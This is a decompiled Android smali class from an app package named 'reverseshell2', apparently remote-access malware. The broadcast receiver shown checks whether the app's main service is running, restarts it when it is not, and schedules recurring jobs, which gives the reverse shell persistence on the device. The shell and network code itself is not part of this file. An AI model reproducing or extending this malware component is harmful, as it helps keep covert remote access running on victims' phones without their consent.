.class public Lcom/example/reverseshell2/broadcastReciever;
.super Landroid/content/BroadcastReceiver;
.source "broadcastReciever.java"


# static fields
.field static TAG:Ljava/lang/String; = "broadcastRecieverClass"


# direct methods
.method static constructor <clinit>()V
    .locals 0

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 9
    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V

    return-void
.end method

.method private isMyServiceRunning(Landroid/content/Context;)Z
    .locals 3

    .line 34
    const-string v0, "activity"

    invoke-virtual {p1, v0}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p1

    check-cast p1, Landroid/app/ActivityManager;

    const/4 v0, 0x0

    if-nez p1, :cond_0

    return v0

    :cond_0
    const v1, 0x7fffffff

    .line 38
    invoke-virtual {p1, v1}, Landroid/app/ActivityManager;->getRunningServices(I)Ljava/util/List;

    move-result-object p1

    invoke-interface {p1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object p1

    :cond_1
    invoke-interface {p1}, Ljava/util/Iterator;->hasNext()Z

    move-result v1

    if-eqz v1, :cond_2

    invoke-interface {p1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/app/ActivityManager$RunningServiceInfo;

    .line 39
    const-class v2, Lcom/example/reverseshell2/mainService;

    invoke-virtual {v2}, Ljava/lang/Class;->getName()Ljava/lang/String;

    move-result-object v2

    iget-object v1, v1, Landroid/app/ActivityManager$RunningServiceInfo;->service:Landroid/content/ComponentName;

    invoke-virtual {v1}, Landroid/content/ComponentName;->getClassName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_1

    const/4 p1, 0x1

    return p1

    :cond_2
    return v0
.end method


# virtual methods
.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .locals 3

    .line 15
    sget-object v0, Lcom/example/reverseshell2/broadcastReciever;->TAG:Ljava/lang/String;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "Received "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {v1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p2

    invoke-static {v0, p2}, Landroid/util/Log;->i(Ljava/lang/String;Ljava/lang/String;)I

    .line 16
    invoke-direct {p0, p1}, Lcom/example/reverseshell2/broadcastReciever;->isMyServiceRunning(Landroid/content/Context;)Z

    move-result p2

    if-eqz p2, :cond_0

    .line 17
    sget-object p1, Lcom/example/reverseshell2/broadcastReciever;->TAG:Ljava/lang/String;

    const-string p2, "Service already running"

    invoke-static {p1, p2}, Landroid/util/Log;->v(Ljava/lang/String;Ljava/lang/String;)I

    return-void

    .line 20
    :cond_0
    sget-object p2, Lcom/example/reverseshell2/broadcastReciever;->TAG:Ljava/lang/String;

    const-string v0, "Restarting service"

    invoke-static {p2, v0}, Landroid/util/Log;->v(Ljava/lang/String;Ljava/lang/String;)I

    .line 22
    :try_start_0
    invoke-static {p1}, Lcom/example/reverseshell2/mainService;->start(Landroid/content/Context;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception p2

    .line 24
    sget-object v0, Lcom/example/reverseshell2/broadcastReciever;->TAG:Ljava/lang/String;

    const-string v1, "Foreground service start blocked"

    invoke-static {v0, v1, p2}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I

    .line 27
    :goto_0
    :try_start_1
    new-instance p2, Lcom/example/reverseshell2/functions;

    invoke-direct {p2, p1}, Lcom/example/reverseshell2/functions;-><init>(Landroid/content/Context;)V

    invoke-virtual {p2, p1}, Lcom/example/reverseshell2/functions;->jobScheduler(Landroid/content/Context;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_1

    :catch_1
    move-exception p1

    .line 29
    sget-object p2, Lcom/example/reverseshell2/broadcastReciever;->TAG:Ljava/lang/String;

    const-string v0, "Job scheduling failed"

    invoke-static {p2, v0, p1}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I

    :goto_1
    return-void
.end method
